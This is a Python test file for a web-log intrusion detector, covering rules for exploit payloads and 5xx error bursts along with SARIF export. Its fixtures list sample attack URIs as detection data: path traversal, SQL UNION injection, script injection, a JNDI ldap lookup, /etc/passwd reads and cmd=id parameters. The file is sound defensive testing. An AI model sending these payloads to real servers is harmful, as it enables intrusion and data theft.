"""Unit, ReDoS-safety and SARIF tests for LS009 (exploit payloads) and LS010 (5xx bursts)."""

from __future__ import annotations

import json
import time

import jsonschema
import pytest

from log_sentinel.detector import DetectionThresholds, detect_alerts, exploit_payload_families
from log_sentinel.models import Alert, AnalysisReport, Severity
from log_sentinel.parsers import MAX_FIELD_LEN, MAX_JSON_LINE_LEN, parse_lines
from log_sentinel.sarif import FINGERPRINT_KEY, report_to_sarif

# Documentation-only addresses (RFC 5737) and domains (RFC 2606).
ATTACKER = "203.0.113.9"
OTHER = "203.0.113.10"
BASE_TS = 1_764_590_400  # 2025-12-01T12:00:00Z

SARIF_MINIMAL_SCHEMA = {
    "type": "object",
    "required": ["version", "runs"],
    "properties": {"version": {"const": "2.1.0"}, "runs": {"type": "array", "minItems": 1}},
}


def caddy(
    uri: str,
    ts: float = BASE_TS,
    ip: str = ATTACKER,
    status: int = 200,
    host: str = "app.example.com",
) -> str:
    request = {"client_ip": ip, "uri": uri, "host": host}
    return json.dumps({"ts": ts, "request": request, "status": status})


def rule_alerts(lines: list[str], rule_id: str, **thresholds) -> list[Alert]:
    cfg = DetectionThresholds(**thresholds) if thresholds else None
    return [a for a in detect_alerts(parse_lines(lines), thresholds=cfg) if a.rule_id == rule_id]


# --- LS009: exploit payloads -----------------------------------------------------------------


@pytest.mark.parametrize(
    ("uri", "family"),
    [
        ("/static/../../etc/hosts", "path traversal"),
        ("/dl?file=..%2F..%2Fsecret", "path traversal"),
        ("/dl?file=%252e%252e%252fsecret", "path traversal"),
        ("/a/%2E%2E/b", "path traversal"),
        ("/dl?file=..\\..\\windows", "path traversal"),
        ("/p?id=1+UNION+SELECT+1,2", "SQL injection"),
        ("/p?id=1%20union%20all%20select%20null", "SQL injection"),
        ("/p?id=1/**/union/**/select/**/1", "SQL injection"),
        ("/s?q=%3Cscript%3Ealert(1)%3C/script%3E", "script injection"),
        ("/s?q=<SCRIPT>", "script injection"),
        ("/x?u=$%7Bjndi:ldap://example.net/a%7D", "JNDI lookup"),
        ("/view?f=/etc/passwd", "sensitive file read"),
        ("/cgi-bin/x?cmd=id", "command parameter"),
        ("/shell?a=1&cmd=whoami", "command parameter"),
    ],
)
def test_ls009_detects_each_payload_family(uri: str, family: str) -> None:
    assert family in exploit_payload_families(uri)
    (alert,) = rule_alerts([caddy(uri)], "LS009")
    assert alert.severity is Severity.HIGH
    assert alert.src_ip == ATTACKER
    assert alert.mitre_technique.startswith("T1190")
    assert "Art. 21(2)(b)" in alert.nis2_reference
    assert family in alert.detail


@pytest.mark.parametrize(
    "uri",
    [
        "/",
        "/index.html",
        "/files/report..final.pdf",
        "/search?q=..",
        "/search?q=wait...",
        "/compare?range=v1.0..v2.0",
        "/docs/union-selection",
        "/blog/the-union-of-selected-states",
        "/s?q=description",
        "/s?subcmd=list&tcmd=2",
        "/etc/passwords-policy",
        "/price?v=$10",
        "/assets/app.min.js?v=1.2.3",
    ],
)
def test_ls009_has_no_false_positive_on_legitimate_uris(uri: str) -> None:
    assert exploit_payload_families(uri) == set()
    assert rule_alerts([caddy(uri)], "LS009") == []


def test_ls009_detail_names_families_without_echoing_the_payload() -> None:
    (alert,) = rule_alerts([caddy("/s?q=<script>evil()</script>", status=403)], "LS009")
    assert "<script" not in alert.detail and "evil" not in alert.detail
    assert "HTTP 403" in alert.detail


def test_ls009_finds_payloads_beyond_the_display_limit() -> None:
    uri = "/search?q=" + "a" * (MAX_FIELD_LEN * 3) + "&file=/etc/passwd"
    (event,) = parse_lines([caddy(uri)])
    assert len(event.target) == MAX_FIELD_LEN
    assert len(event.uri) == len(uri)
    assert len(rule_alerts([caddy(uri)], "LS009")) == 1


@pytest.mark.parametrize(
    "uri",
    [
        "/" + "." * 100_000,
        "/" + "../" * 50_000,
        "/?" + "&=;#" * 50_000,
        "/" + "%" * 100_000,
        "/" + "union " * 30_000,
        "/" + "${" * 50_000,
        "/" + "/**" * 50_000,
    ],
)
def test_ls009_matching_stays_fast_on_hostile_input(uri: str) -> None:
    started = time.perf_counter()
    exploit_payload_families(uri)
    assert time.perf_counter() - started < 1.0


def test_ls009_parser_keeps_very_long_uris_up_to_the_line_limit() -> None:
    (event,) = parse_lines([caddy("/" + "a" * 100_000)])
    assert len(event.uri) == 100_001
    assert parse_lines([caddy("/" + "a" * MAX_JSON_LINE_LEN)]) == []


@pytest.mark.parametrize("entry", [ATTACKER, "203.0.113.0/24"])
def test_ls009_respects_the_allowlist(entry: str) -> None:
    assert rule_alerts([caddy("/x?cmd=id")], "LS009", allowlist=(entry,)) == []


def test_ls009_threshold_uses_the_sliding_window() -> None:
    lines = [caddy("/x?cmd=id", BASE_TS + i * 100) for i in range(3)]
    assert rule_alerts(lines, "LS009", http_exploit_threshold=3, window_seconds=60) == []
    (alert,) = rule_alerts(lines, "LS009", http_exploit_threshold=3, window_seconds=300)
    assert alert.evidence_count == 3


# --- LS010: upstream 5xx bursts --------------------------------------------------------------


def errors(n: int, *, step: int = 1, status: int = 502, **kwargs) -> list[str]:
    return [caddy("/api", BASE_TS + i * step, status=status, **kwargs) for i in range(n)]


def test_ls010_fires_at_ten_errors_and_not_at_nine() -> None:
    assert rule_alerts(errors(9), "LS010") == []
    (alert,) = rule_alerts(errors(10), "LS010")
    assert alert.severity is Severity.MEDIUM
    assert alert.evidence_count == 10
    assert alert.resource == "app.example.com"
    assert alert.src_ip == ATTACKER
    assert alert.mitre_technique.startswith("T1499")
    assert "Art. 21(2)(c)" in alert.nis2_reference
    assert alert.to_dict()["resource"] == "app.example.com"


def test_ls010_counts_every_5xx_and_nothing_else() -> None:
    mixed = [caddy("/api", BASE_TS + i, status=500 + i % 5) for i in range(10)]
    assert len(rule_alerts(mixed, "LS010")) == 1
    assert rule_alerts(errors(20, status=404), "LS010") == []
    assert rule_alerts(errors(20, status=200), "LS010") == []


def test_ls010_aggregates_clients_of_one_host() -> None:
    lines = errors(6) + errors(6, ip=OTHER)
    (alert,) = rule_alerts(lines, "LS010")
    assert alert.src_ip == "multiple"
    assert "2 client(s)" in alert.detail


def test_ls010_keeps_hosts_apart_ignoring_case_and_port() -> None:
    split = errors(6) + errors(6, host="other.example.com")
    assert rule_alerts(split, "LS010") == []
    same = errors(6) + errors(6, host="APP.example.com:443")
    assert len(rule_alerts(same, "LS010")) == 1


def test_ls010_is_windowed_even_without_a_global_window() -> None:
    spread = errors(10, step=60)  # 9 minutes, more than the default 300 s
    assert rule_alerts(spread, "LS010") == []
    assert len(rule_alerts(spread, "LS010", window_seconds=900)) == 1


def test_ls010_respects_the_allowlist() -> None:
    assert rule_alerts(errors(20), "LS010", allowlist=(ATTACKER,)) == []


# --- SARIF 2.1.0 -----------------------------------------------------------------------------


def test_sarif_export_describes_ls009_and_ls010() -> None:
    lines = [caddy("/x?cmd=id")] + errors(10) + errors(10, host="other.example.com")
    events = parse_lines(lines)
    report = AnalysisReport("access.log", len(events), detect_alerts(events))

    sarif = report_to_sarif(report)
    jsonschema.validate(sarif, SARIF_MINIMAL_SCHEMA)
    run = sarif["runs"][0]
    rules = {r["id"]: r for r in run["tool"]["driver"]["rules"]}

    assert {"LS009", "LS010"} <= set(rules)
    assert rules["LS009"]["properties"]["security-severity"] == "8.0"
    assert rules["LS010"]["properties"]["security-severity"] == "5.5"
    assert "mitre:T1190" in rules["LS009"]["properties"]["tags"]
    assert "mitre:T1499" in rules["LS010"]["properties"]["tags"]

    levels = {r["ruleId"]: r["level"] for r in run["results"]}
    assert levels["LS009"] == "error" and levels["LS010"] == "warning"

    # Two failing hosts must not collapse into one finding in code scanning.
    prints = [
        r["partialFingerprints"][FINGERPRINT_KEY]
        for r in run["results"]
        if r["ruleId"] == "LS010"
    ]
    assert len(prints) == 2 == len(set(prints))
